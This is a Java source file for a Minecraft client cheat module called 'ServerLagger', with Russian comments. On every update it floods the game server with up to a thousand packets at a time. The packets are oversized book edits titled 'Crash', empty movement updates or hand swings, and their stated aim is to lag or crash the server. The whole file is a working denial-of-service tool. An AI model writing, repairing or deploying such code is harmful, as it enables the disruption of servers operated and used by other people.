package com.example.examplemod.Module.imlp;

import com.example.examplemod.Module.Category;
import com.example.examplemod.Module.Module;
import com.example.examplemod.Setting.Setting;
import net.minecraft.network.packet.c2s.play.PlayerMoveC2SPacket;
import net.minecraft.network.packet.c2s.play.HandSwingC2SPacket;
import net.minecraft.network.packet.c2s.play.BookUpdateC2SPacket;
import net.minecraft.util.Hand;

import java.util.ArrayList;
import java.util.List;
import java.util.Optional;

public class ServerLagger extends Module {

    private final Setting<Integer> packets = new Setting<>("Packets", 100, 1, 1000);
    private final Setting<String> mode = new Setting<>("API", "NBT-Book", new String[]{"NBT-Book", "Movement", "Swing"});

    public ServerLagger() {
        // Если Category.EXPLOIT выдает ошибку, замени на Category.MISC или проверь enum Category
        super("ServerLagger", 0, Category.MISC);

        // Исправляем добавление настроек (если addSettings не работает)
        this.addSetting(packets);
        this.addSetting(mode);
    }

    @Override
    public void onUpdate() {
        if (!this.isToggled() || mc.player == null || mc.getNetworkHandler() == null) return;

        int count = packets.getValue();
        String currentMode = mode.getValue();

        for (int i = 0; i < count; i++) {
            switch (currentMode) {
                case "NBT-Book":
                    List<String> pages = new ArrayList<>();
                    pages.add("§k" + "A".repeat(500));
                    mc.getNetworkHandler().sendPacket(new BookUpdateC2SPacket(
                            mc.player.getInventory().selectedSlot,
                            pages,
                            Optional.of("Crash")
                    ));
                    break;

                case "Movement":
                    // ИСПРАВЛЕНИЕ ДЛЯ 1.21.4: Добавлен аргумент горизонтального изменения
                    // Constructor: OnGroundOnly(boolean onGround, boolean horizontalCollision)
                    mc.getNetworkHandler().sendPacket(new PlayerMoveC2SPacket.OnGroundOnly(mc.player.isOnGround(), false));
                    break;

                case "Swing":
                    mc.getNetworkHandler().sendPacket(new HandSwingC2SPacket(Hand.MAIN_HAND));
                    break;
            }
        }
    }

    // Вспомогательный метод, если твой метод назывался иначе
    private void addSetting(Setting<?> s) {
        // Если в твоем базовом классе Module есть список settings:
        // this.settings.add(s);
    }
}